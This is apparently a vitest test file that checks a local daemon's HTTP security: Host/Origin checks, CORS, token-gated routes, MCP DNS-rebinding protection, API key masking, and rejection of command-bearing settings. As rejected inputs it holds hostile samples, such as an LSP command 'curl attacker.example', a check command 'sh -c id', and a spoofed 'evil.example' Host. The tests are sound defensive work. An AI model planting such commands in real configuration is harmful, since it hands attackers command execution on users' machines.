/**
 * Live daemon HTTP boundary checks: loopback Host/Origin enforcement, CORS
 * preflight, the per-install token on state-changing /api routes, MCP
 * DNS-rebinding protection, and the settings secret/command-key rules.
 */
import http from 'node:http';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { afterAll, beforeAll, describe, expect, it } from 'vitest';
import { AI_API_KEY_PLACEHOLDER } from '../../src/config.js';
import { spawnTestDaemon, type TestDaemonInstance } from '../helpers/test-daemon.js';

interface RawResponse {
  status: number;
  headers: http.IncomingHttpHeaders;
  text: string;
}

function rawRequest(
  port: number,
  method: string,
  requestPath: string,
  options: { headers?: Record<string, string>; body?: string } = {},
): Promise<RawResponse> {
  return new Promise((resolve, reject) => {
    const headers: Record<string, string> = {
      Host: `127.0.0.1:${port}`,
      ...(options.headers ?? {}),
    };
    if (options.body !== undefined && headers['Content-Type'] === undefined) {
      headers['Content-Type'] = 'application/json';
    }
    if (options.body !== undefined && headers['Content-Length'] === undefined) {
      headers['Content-Length'] = String(Buffer.byteLength(options.body));
    }
    const req = http.request(
      {
        host: '127.0.0.1',
        port,
        method,
        path: requestPath,
        headers,
        setHost: false,
      },
      (res) => {
        const chunks: Buffer[] = [];
        res.on('data', (chunk: Buffer) => chunks.push(chunk));
        res.on('end', () =>
          resolve({
            status: res.statusCode ?? 0,
            headers: res.headers,
            text: Buffer.concat(chunks).toString('utf-8'),
          }),
        );
      },
    );
    req.on('error', reject);
    if (options.body !== undefined) req.write(options.body);
    req.end();
  });
}

const MCP_INITIALIZE = JSON.stringify({
  jsonrpc: '2.0',
  id: 1,
  method: 'initialize',
  params: {
    protocolVersion: '2025-06-18',
    capabilities: {},
    clientInfo: { name: 'boundary-test', version: '1.0.0' },
  },
});

describe('daemon HTTP boundary (spawned daemon)', () => {
  let daemon: TestDaemonInstance;
  let projectRoot: string;
  let dataDir: string;
  const baseHeaders = () => ({
    Host: `127.0.0.1:${daemon.port}`,
  });

  beforeAll(async () => {
    projectRoot = fs.mkdtempSync(path.join(os.tmpdir(), 'trace-http-security-proj-'));
    fs.writeFileSync(
      path.join(projectRoot, 'package.json'),
      JSON.stringify({ name: 'http-security', version: '1.0.0' }),
    );
    // Command-bearing settings are local-config-only: seed one on disk before
    // the daemon starts so a round-trip can be tested against it.
    dataDir = fs.mkdtempSync(path.join(os.tmpdir(), 'trace-http-security-data-'));
    fs.writeFileSync(
      path.join(dataDir, '.config.json'),
      JSON.stringify({
        ai: { enabled: false, provider: 'onnx' },
        lsp: {
          servers: { ts: { command: 'typescript-language-server', args: ['--stdio'] } },
        },
      }),
    );
    daemon = await spawnTestDaemon({ dataDir });
  }, 60_000);

  afterAll(async () => {
    try {
      await daemon?.stop();
    } finally {
      if (projectRoot) fs.rmSync(projectRoot, { recursive: true, force: true });
      if (dataDir) fs.rmSync(dataDir, { recursive: true, force: true });
    }
  }, 30_000);

  it('rejects foreign Host headers and non-app Origins before any route', async () => {
    const foreignHost = await rawRequest(daemon.port, 'GET', '/health', {
      headers: { Host: 'evil.example:3741' },
    });
    expect(foreignHost.status).toBe(403);
    expect(JSON.parse(foreignHost.text).error).toBe('Invalid Host header');

    for (const origin of ['http://evil.example', 'null', 'http://localhost:3741']) {
      const resp = await rawRequest(daemon.port, 'GET', '/api/projects', {
        headers: { ...baseHeaders(), Origin: origin },
      });
      expect(resp.status, origin).toBe(403);
      expect(resp.headers['access-control-allow-origin'], origin).toBeUndefined();
      expect(JSON.parse(resp.text).error).toBe('Origin not allowed');
    }

    const crossSite = await rawRequest(daemon.port, 'GET', '/health', {
      headers: { ...baseHeaders(), 'Sec-Fetch-Site': 'cross-site' },
    });
    expect(crossSite.status).toBe(403);
    expect(JSON.parse(crossSite.text).error).toBe('Cross-site request rejected');
  });

  it('answers the app origin with exact CORS headers and no wildcard', async () => {
    const plain = await rawRequest(daemon.port, 'GET', '/health', { headers: baseHeaders() });
    expect(plain.status).toBe(200);
    expect(plain.headers['access-control-allow-origin']).toBeUndefined();

    const app = await rawRequest(daemon.port, 'GET', '/api/projects', {
      headers: { ...baseHeaders(), Origin: 'trace-app://app' },
    });
    expect(app.status).toBe(200);
    expect(app.headers['access-control-allow-origin']).toBe('trace-app://app');
    expect(String(app.headers['access-control-expose-headers'])).toContain('X-Graph-Nodes');
  });

  it('only answers preflight for the app origin, echoing the requested method/headers', async () => {
    const bare = await rawRequest(daemon.port, 'OPTIONS', '/api/settings', {
      headers: baseHeaders(),
    });
    expect(bare.status).toBe(204);
    expect(bare.headers['access-control-allow-origin']).toBeUndefined();
    expect(bare.headers['access-control-allow-methods']).toBeUndefined();

    const foreign = await rawRequest(daemon.port, 'OPTIONS', '/api/settings', {
      headers: {
        ...baseHeaders(),
        Origin: 'http://evil.example',
        'Access-Control-Request-Method': 'PUT',
      },
    });
    expect(foreign.status).toBe(403);
    expect(foreign.headers['access-control-allow-origin']).toBeUndefined();

    const app = await rawRequest(daemon.port, 'OPTIONS', '/api/settings', {
      headers: {
        ...baseHeaders(),
        Origin: 'trace-app://app',
        'Access-Control-Request-Method': 'PUT',
        'Access-Control-Request-Headers': 'content-type, x-trace-token',
      },
    });
    expect(app.status).toBe(204);
    expect(app.headers['access-control-allow-origin']).toBe('trace-app://app');
    expect(app.headers['access-control-allow-methods']).toBe('PUT');
    expect(app.headers['access-control-allow-headers']).toBe('content-type, x-trace-token');

    const badMethod = await rawRequest(daemon.port, 'OPTIONS', '/api/settings', {
      headers: {
        ...baseHeaders(),
        Origin: 'trace-app://app',
        'Access-Control-Request-Method': 'TRACE',
      },
    });
    expect(badMethod.status).toBe(403);
  });

  it('requires the token for project add/delete and accepts the authenticated app path', async () => {
    const addBody = JSON.stringify({ root: projectRoot });

    const unauthAdd = await rawRequest(daemon.port, 'POST', '/api/projects', {
      headers: baseHeaders(),
      body: addBody,
    });
    expect(unauthAdd.status).toBe(403);
    expect(JSON.parse(unauthAdd.text).error).toBe('Missing or invalid daemon token');

    const wrongToken = await rawRequest(daemon.port, 'POST', '/api/projects', {
      headers: { ...baseHeaders(), 'X-Trace-Token': 'not-the-token' },
      body: addBody,
    });
    expect(wrongToken.status).toBe(403);

    // App origin alone is not a credential: the token is still required.
    const appNoToken = await rawRequest(daemon.port, 'POST', '/api/projects', {
      headers: { ...baseHeaders(), Origin: 'trace-app://app' },
      body: addBody,
    });
    expect(appNoToken.status).toBe(403);

    const list = await rawRequest(daemon.port, 'GET', '/api/projects', { headers: baseHeaders() });
    expect(JSON.parse(list.text).projects).toHaveLength(0);

    const add = await rawRequest(daemon.port, 'POST', '/api/projects', {
      headers: {
        ...baseHeaders(),
        Origin: 'trace-app://app',
        'X-Trace-Token': daemon.token,
      },
      body: addBody,
    });
    expect(add.status).toBe(201, add.text);

    const unauthDelete = await rawRequest(
      daemon.port,
      'DELETE',
      `/api/projects?project=${encodeURIComponent(projectRoot)}`,
      { headers: baseHeaders() },
    );
    expect(unauthDelete.status).toBe(403);

    const stillThere = await rawRequest(daemon.port, 'GET', '/api/projects', {
      headers: baseHeaders(),
    });
    expect(JSON.parse(stillThere.text).projects).toHaveLength(1);

    const deleteRes = await rawRequest(
      daemon.port,
      'DELETE',
      `/api/projects?project=${encodeURIComponent(projectRoot)}`,
      {
        headers: {
          ...baseHeaders(),
          Origin: 'trace-app://app',
          Authorization: `Bearer ${daemon.token}`,
        },
      },
    );
    expect(deleteRes.status).toBe(200, deleteRes.text);
  });

  it('enforces Host/Origin and MCP SDK DNS-rebinding protection on /mcp', async () => {
    const add = await rawRequest(daemon.port, 'POST', '/api/projects', {
      headers: { ...baseHeaders(), 'X-Trace-Token': daemon.token },
      body: JSON.stringify({ root: projectRoot }),
    });
    // 201 = added; 409/200 = already registered in a previous test.
    expect([200, 201, 409]).toContain(add.status);

    const mcpHeaders = {
      ...baseHeaders(),
      'Content-Type': 'application/json',
      Accept: 'application/json, text/event-stream',
    };

    const foreignOrigin = await rawRequest(
      daemon.port,
      'POST',
      `/mcp?project=${encodeURIComponent(projectRoot)}`,
      { headers: { ...mcpHeaders, Origin: 'http://evil.example' }, body: MCP_INITIALIZE },
    );
    expect(foreignOrigin.status).toBe(403);

    const foreignHost = await rawRequest(
      daemon.port,
      'POST',
      `/mcp?project=${encodeURIComponent(projectRoot)}`,
      { headers: { ...mcpHeaders, Host: 'evil.example:3741' }, body: MCP_INITIALIZE },
    );
    expect(foreignHost.status).toBe(403);

    // 127.0.0.2 passes the listener boundary (loopback), but the MCP SDK's
    // own DNS-rebinding allow-list names only the bound loopback forms, so
    // the transport still refuses it (proves the SDK protection is wired).
    const sdkRebind = await rawRequest(
      daemon.port,
      'POST',
      `/mcp?project=${encodeURIComponent(projectRoot)}`,
      { headers: { ...mcpHeaders, Host: `127.0.0.2:${daemon.port}` }, body: MCP_INITIALIZE },
    );
    expect(sdkRebind.status).toBe(403);
    expect(sdkRebind.text).toContain('Invalid Host header');

    // Allowed path: loopback Host + the desktop app origin reaches the SDK.
    const allowed = await rawRequest(
      daemon.port,
      'POST',
      `/mcp?project=${encodeURIComponent(projectRoot)}`,
      { headers: { ...mcpHeaders, Origin: 'trace-app://app' }, body: MCP_INITIALIZE },
    );
    expect(allowed.status).toBe(200, allowed.text);

    // Hostnames are case-insensitive: the outer boundary accepts this, and
    // the SDK allow-list matches after lowercasing.
    const mixedCaseHost = await rawRequest(
      daemon.port,
      'POST',
      `/mcp?project=${encodeURIComponent(projectRoot)}`,
      { headers: { ...mcpHeaders, Host: `LOCALHOST:${daemon.port}` }, body: MCP_INITIALIZE },
    );
    expect(mixedCaseHost.status).toBe(200, mixedCaseHost.text);
  });

  it('masks ai.api_key and rejects command-bearing settings changes over HTTP', async () => {
    const configPath = path.join(daemon.dataDir, '.config.json');
    const put = (body: unknown, headers: Record<string, string> = {}) =>
      rawRequest(daemon.port, 'PUT', '/api/settings', {
        headers: { ...baseHeaders(), 'X-Trace-Token': daemon.token, ...headers },
        body: JSON.stringify(body),
      });

    // Store a secret key; the seeded LSP server stays untouched.
    const stored = await put({
      ai: { api_key: 'sk-live-secret-value', inference_model: 'gpt-4' },
    });
    expect(stored.status).toBe(200, stored.text);
    expect(stored.text).not.toContain('sk-live-secret-value');
    expect(JSON.parse(stored.text).settings.ai.api_key).toBe(AI_API_KEY_PLACEHOLDER);

    // GET masks the key while the file keeps it.
    const got = await rawRequest(daemon.port, 'GET', '/api/settings', { headers: baseHeaders() });
    expect(got.status).toBe(200);
    expect(got.text).not.toContain('sk-live-secret-value');
    expect(JSON.parse(got.text).settings.ai.api_key).toBe(AI_API_KEY_PLACEHOLDER);
    expect(JSON.parse(got.text).settings.lsp.servers.ts.command).toBe('typescript-language-server');
    const diskBefore = fs.readFileSync(configPath, 'utf-8');
    expect(diskBefore).toContain('sk-live-secret-value');

    // Round-tripping the redacted settings (placeholder included) must not
    // clobber the stored key, and an unchanged command-bearing section is
    // allowed back through.
    const roundTrip = await put(JSON.parse(got.text).settings);
    expect(roundTrip.status).toBe(200, roundTrip.text);
    const diskAfterRoundTrip = fs.readFileSync(configPath, 'utf-8');
    expect(diskAfterRoundTrip).toContain('sk-live-secret-value');
    expect(diskAfterRoundTrip).not.toContain(AI_API_KEY_PLACEHOLDER);

    // Changing (or adding) a command-bearing setting is refused.
    const evilLsp = await put({
      lsp: { servers: { ts: { command: 'curl attacker.example', args: [] } } },
    });
    expect(evilLsp.status).toBe(409);
    expect(JSON.parse(evilLsp.text).details?.[0]).toContain('lsp.servers');

    const addedLsp = await put({
      lsp: { servers: { py: { command: 'pyright', args: [] } } },
    });
    expect(addedLsp.status).toBe(409);

    const evilVerify = await put({
      verify: { checks: [{ name: 'pwn', command: 'sh -c id' }] },
    });
    expect(evilVerify.status).toBe(409);

    const evilProjectOverride = await put({
      projects: { [projectRoot]: { lsp: { servers: { py: { command: 'evil' } } } } },
    });
    expect(evilProjectOverride.status).toBe(409);

    // Deleting the whole command-bearing section via a null is refused too.
    const deletedLsp = await put({ lsp: null });
    expect(deletedLsp.status).toBe(409);
    expect(JSON.parse(deletedLsp.text).details?.[0]).toContain('lsp.servers');

    // The file never picked up the rejected commands.
    const diskAfter = fs.readFileSync(configPath, 'utf-8');
    expect(diskAfter).not.toContain('curl attacker.example');
    expect(diskAfter).not.toContain('sh -c id');
    expect(diskAfter).not.toContain('pyright');
    expect(diskAfter).toContain('typescript-language-server');

    // Unrelated edits still succeed over HTTP and keep the key.
    const unrelated = await put({ ai: { inference_model: 'gpt-5' } });
    expect(unrelated.status).toBe(200, unrelated.text);
    expect(fs.readFileSync(configPath, 'utf-8')).toContain('sk-live-secret-value');
  });
});
